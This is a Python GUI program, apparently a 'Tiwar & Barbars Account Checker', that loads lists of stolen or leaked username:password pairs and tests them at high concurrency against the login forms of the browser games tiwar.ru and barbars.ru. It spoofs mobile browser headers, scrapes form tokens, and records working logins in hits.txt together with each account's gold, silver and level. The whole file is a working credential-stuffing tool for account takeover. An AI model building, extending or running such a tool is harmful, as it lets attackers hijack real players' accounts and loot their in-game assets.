import asyncio
import aiohttp
import os
import re
import sys
import threading
from bs4 import BeautifulSoup
import customtkinter as ctk
from datetime import datetime
from PIL import Image

# Modern GUI Setup
ctk.set_appearance_mode("Dark")
ctk.set_default_color_theme("blue")

class CheckerApp(ctk.CTk):
    def __init__(self):
        super().__init__()

        self.title("Tiwar & Barbars Account Checker - Advanced Debugging")
        self.geometry("900x700")

        # Variables
        self.running = False
        self.total_accounts = 0
        self.checked_count = 0
        self.hits_count = 0
        self.bad_count = 0
        self.concurrency = 50
        self.accounts_list = []
        
        # Headers (Mobile-like to match the sites better)
        self.headers = {
            "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0.3 Mobile/15E148 Safari/604.1",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
            "Accept-Language": "ru-RU,ru;q=0.8,en-US;q=0.5,en;q=0.3",
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1"
        }

        # Grid Layout
        self.grid_columnconfigure(1, weight=1)
        self.grid_rowconfigure(0, weight=1)

        # Sidebar
        self.sidebar = ctk.CTkFrame(self, width=200, corner_radius=0)
        self.sidebar.grid(row=0, column=0, sticky="nsew")
        self.sidebar.grid_rowconfigure(6, weight=1)

        self.logo_label = ctk.CTkLabel(self.sidebar, text="Checker", font=ctk.CTkFont(size=20, weight="bold"))
        self.logo_label.grid(row=0, column=0, padx=20, pady=(20, 10))

        self.start_button = ctk.CTkButton(self.sidebar, text="Start Check", command=self.toggle_check)
        self.start_button.grid(row=1, column=0, padx=20, pady=10)

        self.load_button = ctk.CTkButton(self.sidebar, text="Load Accounts", command=self.load_accounts)
        self.load_button.grid(row=2, column=0, padx=20, pady=10)

        self.folder_button = ctk.CTkButton(self.sidebar, text="Results Folder", command=self.open_folder)
        self.folder_button.grid(row=3, column=0, padx=20, pady=10)

        self.concurrency_label = ctk.CTkLabel(self.sidebar, text=f"Threads: {self.concurrency}")
        self.concurrency_label.grid(row=4, column=0, padx=20, pady=(10, 0))
        self.concurrency_slider = ctk.CTkSlider(self.sidebar, from_=1, to=200, number_of_steps=20, command=self.update_threads)
        self.concurrency_slider.set(self.concurrency)
        self.concurrency_slider.grid(row=5, column=0, padx=20, pady=10, sticky="n")

        # Main Content
        self.main_frame = ctk.CTkFrame(self, corner_radius=0)
        self.main_frame.grid(row=0, column=1, padx=10, pady=10, sticky="nsew")
        self.main_frame.grid_columnconfigure(0, weight=1)
        self.main_frame.grid_rowconfigure(1, weight=1)

        # Stats Header
        self.stats_frame = ctk.CTkFrame(self.main_frame, height=100)
        self.stats_frame.grid(row=0, column=0, padx=10, pady=10, sticky="ew")
        self.stats_frame.grid_columnconfigure((0, 1, 2, 3), weight=1)

        self.total_label = ctk.CTkLabel(self.stats_frame, text="Total: 0")
        self.total_label.grid(row=0, column=0)
        self.hits_label = ctk.CTkLabel(self.stats_frame, text="Hits: 0", text_color="#2ECC71")
        self.hits_label.grid(row=0, column=1)
        self.bad_label = ctk.CTkLabel(self.stats_frame, text="Bad: 0", text_color="#E74C3C")
        self.bad_label.grid(row=0, column=2)
        self.progress_bar = ctk.CTkProgressBar(self.stats_frame)
        self.progress_bar.grid(row=1, column=0, columnspan=4, padx=20, pady=10, sticky="ew")
        self.progress_bar.set(0)

        # Log View
        self.log_textbox = ctk.CTkTextbox(self.main_frame, font=ctk.CTkFont(family="Consolas", size=11))
        self.log_textbox.grid(row=1, column=0, padx=10, pady=10, sticky="nsew")

        # Log File
        self.log_file = "checker_log.txt"
        with open(self.log_file, "w", encoding="utf-8") as f:
            f.write(f"--- Log started at {datetime.now()} ---\n")

    def log(self, text, color=None):
        timestamp = datetime.now().strftime("%H:%M:%S")
        log_entry = f"[{timestamp}] {text}"
        
        # Write to file
        try:
            with open(self.log_file, "a", encoding="utf-8") as f:
                f.write(log_entry + "\n")
        except:
            pass

        # Update GUI safely
        self.after(0, self._append_log, log_entry)

    def _append_log(self, log_entry):
        self.log_textbox.insert("end", log_entry + "\n")
        self.log_textbox.see("end")

    def update_threads(self, value):
        self.concurrency = int(value)
        self.concurrency_label.configure(text=f"Threads: {self.concurrency}")

    def open_folder(self):
        try:
            os.startfile(os.getcwd())
        except Exception as e:
            self.log(f"Error opening folder: {e}", "#E74C3C")

    def load_accounts(self):
        file_path = ctk.filedialog.askopenfilename(filetypes=[("Text Files", "*.txt")])
        if file_path:
            with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
                self.accounts_list = [line.strip() for line in f if line.strip()]
            self.total_accounts = len(self.accounts_list)
            self.total_label.configure(text=f"Total: {self.total_accounts}")
            self.log(f"Loaded {self.total_accounts} accounts.")

    def toggle_check(self):
        if not self.running:
            if not self.accounts_list:
                self.log("Please load accounts first!", "#E74C3C")
                return
            self.running = True
            self.start_button.configure(text="Stop", fg_color="#E74C3C")
            thread = threading.Thread(target=self.run_async_loop, daemon=True)
            thread.start()
        else:
            self.running = False
            self.start_button.configure(text="Start Check", fg_color=["#3B8ED0", "#1F6AA5"])
            self.log("Stopping...")

    def run_async_loop(self):
        asyncio.run(self.start_checking())

    async def start_checking(self):
        self.checked_count = 0
        self.hits_count = 0
        self.bad_count = 0
        self.update_progress()

        queue = asyncio.Queue()
        for acc in self.accounts_list:
            queue.put_nowait(acc)

        workers = []
        for _ in range(self.concurrency):
            workers.append(asyncio.create_task(self.worker(queue)))

        await queue.join()
        for w in workers:
            w.cancel()

        self.running = False
        self.after(0, lambda: self.start_button.configure(text="Start Check", fg_color=["#3B8ED0", "#1F6AA5"]))
        self.log("Checking finished!")

    async def worker(self, queue):
        timeout = aiohttp.ClientTimeout(total=45) 
        while self.running:
            try:
                line = await queue.get()
                site, user, pwd = self.smart_parse(line)
                
                if not user or not pwd:
                    self.bad_count += 1
                    queue.task_done()
                    continue

                self.log(f"[DEBUG] Parsed {site.upper()}: User='{user}', Pass='{pwd}'")

                async with aiohttp.ClientSession(timeout=timeout) as session:
                    if site == "tiwar":
                        await self.check_tiwar(session, user, pwd)
                    elif site == "barbars":
                        await self.check_barbars(session, user, pwd)
                    else:
                        await self.check_tiwar(session, user, pwd)
                        await self.check_barbars(session, user, pwd)

                self.checked_count += 1
                self.update_progress()
                queue.task_done()
            except asyncio.CancelledError:
                break
            except Exception as e:
                self.bad_count += 1
                queue.task_done()

    def smart_parse(self, line):
        line = line.strip()
        if not line: return "unknown", None, None
        
        site = "unknown"
        if "TIWAR" in line.upper(): site = "tiwar"
        if "BARBARS" in line.upper(): site = "barbars"

        line = line.replace("::", ":")
        parts = [p.strip() for p in line.split(":") if p.strip()]
        
        if len(parts) >= 2:
            pwd = parts[-1]
            user = parts[-2]
            
            if "/" in user: user = user.split("/")[-1]
            if ";" in user: user = user.split(";")[-1]
            if "=" in user: user = user.split("=")[-1]

            garbage = ["loginForm", "wicket", "interface", "IFormSubmitListener", "login", "jsessionid"]
            if any(g.lower() in user.lower() for g in garbage) or "form" in user.lower():
                return site, None, None

            return site, user, pwd

        return site, None, None

    async def check_tiwar(self, session, user, pwd):
        self.log(f"[TIWAR] Request 1: GET Home")
        try:
            async with session.get("https://tiwar.ru/", headers=self.headers) as r:
                pass
            
            self.log(f"[TIWAR] Request 2: POST Login")
            url = "https://tiwar.ru/?sign_in=1" # Using specific sign_in URL
            data = {"login": user, "pass": pwd, "go": "Войти"}
            print(user + "  "+ pwd)
            headers = self.headers.copy()
            headers["Referer"] = "https://tiwar.ru/?sign_in=1"
            
            async with session.post(url, data=data, headers=headers, allow_redirects=True) as resp:
                text = await resp.text()
                status = resp.status
                self.log(f"[TIWAR] Response Status: {status}")

                if "/user/" in text or "logout" in text.lower():
                    self.log(f"[TIWAR] SUCCESS: Extracting stats...")
                    stats = await self.extract_tiwar_stats(session)
                    self.save_hit(f"TIWAR: {user}:{pwd}", stats)
                    self.hits_count += 1
                    self.log(f"HIT (Tiwar): {user}", "#2ECC71")
                else:
                    reason = "Wrong Credentials" if "error" in text.lower() or "неверный" in text.lower() else "Unknown Rejection"
                    self.log(f"[TIWAR] FAIL: {reason} (Snippet: {text[:50].strip()}...)")
                    self.bad_count += 1
                    self.save_bad(f"{user}:{pwd} (Tiwar) - {reason}")
        except Exception as e:
            self.log(f"[TIWAR] ERROR: {e}")
            self.bad_count += 1

    async def check_barbars(self, session, user, pwd):
        self.log(f"[BARBARS] Request 1: GET Login Page")
        try:
            async with session.get("https://barbars.ru/login", headers=self.headers) as resp:
                html = await resp.text()
                soup = BeautifulSoup(html, "html.parser")
                
                form = soup.find("form", id="loginForm") or soup.find("form")
                if not form:
                    self.log(f"[BARBARS] FAIL: No Login Form found")
                    self.bad_count += 1
                    return
                
                action = form.get("action")
                if not action.startswith("http"):
                    action = "https://barbars.ru/" + action.lstrip("/")
                
                hidden_input = soup.find("input", attrs={"type": "hidden", "name": re.compile(r".*_hf_0")})
                if not hidden_input:
                    self.log(f"[BARBARS] FAIL: No Wicket Token found")
                    self.bad_count += 1
                    return
                
                hidden_name = hidden_input.get("name")
                hidden_val = hidden_input.get("value", "")
                self.log(f"[BARBARS] Found Token: {hidden_name}={hidden_val}")

            self.log(f"[BARBARS] Request 2: POST Login")
            data = {"login": user, "password": pwd, hidden_name: hidden_val, "ok": "Войти"}
            headers = self.headers.copy()
            headers["Referer"] = "https://barbars.ru/login"
            
            async with session.post(action, data=data, headers=headers, allow_redirects=True) as resp:
                text = await resp.text()
                status = resp.status
                self.log(f"[BARBARS] Response Status: {status}")

                if "logout" in text.lower() or "/user" in text or "войти" not in text.lower():
                    self.log(f"[BARBARS] SUCCESS: Extracting stats...")
                    stats = await self.extract_barbars_stats(session)
                    self.save_hit(f"BARBARS: {user}:{pwd}", stats)
                    self.hits_count += 1
                    self.log(f"HIT (Barbars): {user}", "#2ECC71")
                else:
                    reason = "Unauthorized"
                    self.log(f"[BARBARS] FAIL: {reason} (Snippet: {text[:50].strip()}...)")
                    self.bad_count += 1
                    self.save_bad(f"{user}:{pwd} (Barbars) - {reason}")
        except Exception as e:
            self.log(f"[BARBARS] ERROR: {e}")
            self.bad_count += 1

    async def extract_tiwar_stats(self, session):
        profile_url = "https://tiwar.ru/user/"
        stats = {}
        try:
            async with session.get(profile_url, headers=self.headers) as resp:
                html = await resp.text()
                soup = BeautifulSoup(html, "html.parser")
                text = soup.get_text()
                
                stats['Level'] = re.search(r'Уровень:\s*(\d+)', text) or re.search(r'(\d+)\s*ур', text)
                stats['Might'] = re.search(r'Сила:\s*([\d\']+)', text) or re.search(r'([\d\']+)\s*мощь', text)
                stats['HP'] = re.search(r'Жизнь:\s*([\d\/]+)', text) or re.search(r'(\d+)\s*хп', text)
                
                html_str = str(soup)
                stats['Gold'] = re.search(r'gold\.png.*?(\d+)', html_str)
                stats['Silver'] = re.search(r'silver\.png.*?(\d+)', html_str)

                for k, v in stats.items():
                    if v: stats[k] = v.group(1).replace("'", "")
                    else: stats[k] = "N/A"
        except Exception as e:
            self.log(f"[STATS] Tiwar Error: {e}")
        return stats

    async def extract_barbars_stats(self, session):
        profile_url = "https://barbars.ru/user"
        stats = {}
        try:
            async with session.get(profile_url, headers=self.headers) as resp:
                html = await resp.text()
                soup = BeautifulSoup(html, "html.parser")
                text = soup.get_text()
                
                stats['Level'] = re.search(r'(\d+)\s*ур', text)
                stats['Power'] = re.search(r'Сумма:\s*(\d+)', text) or re.search(r'сила:\s*(\d+)', text)
                stats['HP'] = re.search(r'здоровье:\s*(\d+)', text)
                
                money = re.findall(r'(\d+)', text)
                if len(money) > 5:
                    stats['Silver'] = money[0]
                    stats['Gold'] = money[1]
                
                for k, v in stats.items():
                    if isinstance(v, re.Match): stats[k] = v.group(1)
                    elif isinstance(v, str): pass
                    else: stats[k] = "N/A"
        except Exception as e:
            self.log(f"[STATS] Barbars Error: {e}")
        return stats

    def save_hit(self, account, stats):
        with open("hits.txt", "a", encoding="utf-8") as f:
            f.write(f"{account}\n")
            for k, v in stats.items():
                f.write(f"{k}: {v}\n")
            f.write("-" * 30 + "\n")

    def save_bad(self, account):
        with open("bad.txt", "a", encoding="utf-8") as f:
            f.write(f"{account}\n")

    def update_progress(self):
        if self.total_accounts > 0:
            progress = self.checked_count / self.total_accounts
            self.progress_bar.set(progress)
            self.hits_label.configure(text=f"Hits: {self.hits_count}")
            self.bad_label.configure(text=f"Bad: {self.bad_count}")

if __name__ == "__main__":
    app = CheckerApp()
    app.mainloop()